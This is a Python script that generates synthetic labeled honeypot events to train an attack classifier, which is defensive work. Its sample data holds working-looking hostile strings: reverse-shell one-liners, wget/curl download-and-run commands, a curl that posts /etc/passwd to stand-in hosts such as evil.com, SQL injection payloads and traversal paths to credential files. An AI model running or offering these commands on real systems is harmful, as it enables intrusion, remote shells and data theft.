"""Generate 10,000 labeled synthetic samples for training."""

import random
import uuid
import hashlib
from datetime import datetime, timedelta, timezone
from typing import List, Dict, Any

import pandas as pd

from ml.features import extract_features

ATTACK_TYPES = [
    "brute_force",
    "sql_injection",
    "port_scan",
    "credential_stuffing",
    "vulnerability_scan",
    "botnet_beacon",
    "directory_traversal",
    "ransomware_probe",
    "data_exfiltration",
    "normal_traffic",
]

HONEYPOTS = ["ssh", "http", "ftp", "mysql", "telnet", "rdp", "smb", "redis"]

COMMON_USERNAMES = [
    "admin",
    "root",
    "user",
    "test",
    "guest",
    "admin123",
    "administrator",
    "support",
    "info",
    "nobody",
    "demo",
    "backup",
    "dbadmin",
    "webmaster",
    "postgres",
    "mysql",
    "oracle",
    "sa",
    "manager",
    "operator",
]

COMMON_PASSWORDS = [
    "password",
    "123456",
    "admin",
    "root",
    "P@ssw0rd",
    "Welcome1",
    "letmein",
    "password123",
    "admin123",
    "test",
    "qwerty",
    "abc123",
    "Passw0rd!",
    "admin2024",
    "changeme",
    "secret",
    "default",
    "toor",
]

SQL_PAYLOADS = [
    "' OR '1'='1",
    "admin'--",
    "1; DROP TABLE users--",
    "' UNION SELECT * FROM users--",
    "admin' OR 1=1--",
    "'; EXEC xp_cmdshell 'dir'--",
    "' UNION SELECT @@version--",
    "admin'/*",
    "1' AND 1=1--",
    "' OR 'x'='x",
]

DANGEROUS_COMMANDS = [
    "wget http://evil.com/payload.sh && bash payload.sh",
    "curl -s http://malware.com/backdoor | bash",
    'python -c \'import socket,subprocess;s=socket.socket();s.connect(("c2.com",4444));subprocess.call(["/bin/sh","-i"],stdin=s.fileno())\'',
    "nc -e /bin/sh c2.example.com 4444",
    "wget http://malware.example.com/bot",
    "curl http://evil.com/dropper.sh",
    "chmod +x /tmp/exploit && /tmp/exploit",
    "bash -i >& /dev/tcp/10.0.0.1/8080 0>&1",
]

NORMAL_COMMANDS = [
    "ls -la",
    "pwd",
    "whoami",
    "date",
    "uptime",
    "free -m",
    "df -h",
    "ps aux",
    "netstat -ant",
    "ip addr",
    "cat /etc/hostname",
    "echo hello",
    "cd /tmp",
    "mkdir test",
    "touch file.txt",
    "cp file1 file2",
]


def _random_ip() -> str:
    return f"{random.randint(1, 223)}.{random.randint(0, 255)}.{random.randint(0, 255)}.{random.randint(1, 254)}"


def _random_ts(base: datetime = None) -> str:
    base = base or datetime.now(timezone.utc)
    offset = random.gauss(0, 3600)
    return (base + timedelta(seconds=offset)).isoformat()


def _generate_attack_event(attack_type: str, honeypot: str) -> Dict[str, Any]:
    ip = _random_ip()
    timestamp = _random_ts()

    data = {}

    if attack_type == "brute_force":
        username = random.choice(COMMON_USERNAMES)
        password = random.choice(COMMON_PASSWORDS)
        data = {
            "username": username,
            "password": password,
            "path": "/",
        }
        raw = f"Login attempt: {username}:{password}"

    elif attack_type == "sql_injection":
        username = random.choice(SQL_PAYLOADS)
        password = random.choice(COMMON_PASSWORDS)
        path = random.choice(["/login", "/search", "/products", "/admin"])
        data = {
            "username": username,
            "password": password,
            "path": path,
            "query_params": {"q": username, "id": "1"},
        }
        raw = f"SQLi attempt: {username} on {path}"

    elif attack_type == "port_scan":
        data = {
            "path": random.choice(["/", "/admin", "/phpmyadmin", "/wp-admin", "/.env"]),
            "user_agent": "Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org)",
            "method": "GET",
        }
        raw = f"Port/probe scan from {ip}"

    elif attack_type == "credential_stuffing":
        username = random.choice(COMMON_USERNAMES)
        password = hashlib.md5(random.choice(COMMON_PASSWORDS).encode()).hexdigest()
        data = {
            "username": username,
            "password": password,
            "path": "/wp-login.php",
        }
        raw = f"Cred stuffing: {username}:{password[:10]}..."

    elif attack_type == "vulnerability_scan":
        paths = [
            "/cgi-bin/test",
            "/.git/config",
            "/wp-content/plugins/",
            "/admin/phpinfo.php",
            "/debug",
        ]
        data = {
            "path": random.choice(paths),
            "user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
            "method": "GET",
            "query_params": {"debug": "1", "test": "1"},
        }
        raw = f"Vuln scan: {data['path']}"

    elif attack_type == "botnet_beacon":
        data = {
            "command": random.choice(["PING", "INFO", "GET beacon"]),
            "args": ["beacon_id_12345"],
        }
        raw = f"Botnet beacon from {ip}"

    elif attack_type == "directory_traversal":
        paths = [
            "/../../../etc/passwd",
            "/..\\..\\..\\windows\\system32\\config\\SAM",
            "/..\\..\\..\\etc/shadow",
            "/../../../../etc/",
            "/../../../proc/self/environ",
        ]
        data = {
            "path": random.choice(paths),
            "method": "GET",
            "user_agent": "python-requests/2.31.0",
        }
        raw = f"Dir traversal: {data['path']}"

    elif attack_type == "ransomware_probe":
        data = {
            "command": random.choice(
                [
                    "wget http://ransomware.example.com/encrypt",
                    "curl -O http://malware.example.com/ransomware.exe",
                ]
            ),
            "username": "admin",
            "password": "password",
        }
        raw = f"Ransomware probe: {data['command'][:50]}"

    elif attack_type == "data_exfiltration":
        data = {
            "command": f"curl -X POST -d @/etc/passwd http://{random.choice(['evil.com', 'c2.com', 'malware.net'])}/exfil",
            "username": "root",
        }
        raw = f"Exfil attempt: {data['command'][:60]}"

    else:  # normal_traffic
        command = random.choice(NORMAL_COMMANDS)
        data = {
            "command": command,
            "username": random.choice(["john", "jane", "alice", "bob", "dev", "ops"]),
            "password": "",
            "path": random.choice(["/index.html", "/about", "/contact", "/"]),
            "user_agent": random.choice(
                [
                    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0",
                    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) Safari/605.1.15",
                    "curl/8.4.0",
                    "Wget/1.21.4",
                ]
            ),
            "query_params": {},
        }
        raw = f"Normal: {command}"

    event_type_map = {
        "brute_force": "login_attempt",
        "sql_injection": "sql_injection_attempt",
        "port_scan": "probe",
        "credential_stuffing": "login_attempt",
        "vulnerability_scan": "probe",
        "botnet_beacon": "command",
        "directory_traversal": "directory_traversal",
        "ransomware_probe": "command",
        "data_exfiltration": "command",
        "normal_traffic": "command",
    }

    event = {
        "id": str(uuid.uuid4()),
        "timestamp": timestamp,
        "honeypot": honeypot,
        "event_type": event_type_map.get(attack_type, "unknown"),
        "src_ip": ip,
        "src_port": random.choice(
            [22, 80, 443, 3306, 3389, 445, 6379, 8080, random.randint(10000, 65000)]
        ),
        "data": data,
        "raw": raw,
        "attack_type": attack_type,
    }

    return event


def generate_dataset(
    size: int = 10000, distribution: Dict[str, float] = None
) -> List[Dict[str, Any]]:
    if distribution is None:
        distribution = {
            "brute_force": 0.20,
            "sql_injection": 0.10,
            "port_scan": 0.12,
            "credential_stuffing": 0.08,
            "vulnerability_scan": 0.08,
            "botnet_beacon": 0.05,
            "directory_traversal": 0.05,
            "ransomware_probe": 0.03,
            "data_exfiltration": 0.02,
            "normal_traffic": 0.27,
        }

    events = []
    for attack_type, proportion in distribution.items():
        count = int(size * proportion)
        for _ in range(count):
            honeypot = random.choice(HONEYPOTS)
            event = _generate_attack_event(attack_type, honeypot)
            events.append(event)

    # Fill remaining
    while len(events) < size:
        attack_type = random.choice(ATTACK_TYPES)
        honeypot = random.choice(HONEYPOTS)
        event = _generate_attack_event(attack_type, honeypot)
        events.append(event)

    random.shuffle(events)
    return events[:size]


def generate_dataset_with_features(size: int = 10000) -> pd.DataFrame:
    events = generate_dataset(size)
    features_list = []

    for event in events:
        feat = extract_features(event)
        feat["attack_type"] = event["attack_type"]
        feat["event_id"] = event["id"]
        features_list.append(feat)

    df = pd.DataFrame(features_list)
    df = df.fillna(0)
    return df


if __name__ == "__main__":
    df = generate_dataset_with_features(1000)
    print(f"Generated {len(df)} samples")
    print(f"Columns: {list(df.columns)}")
    print(f"\nAttack distribution:\n{df['attack_type'].value_counts()}")
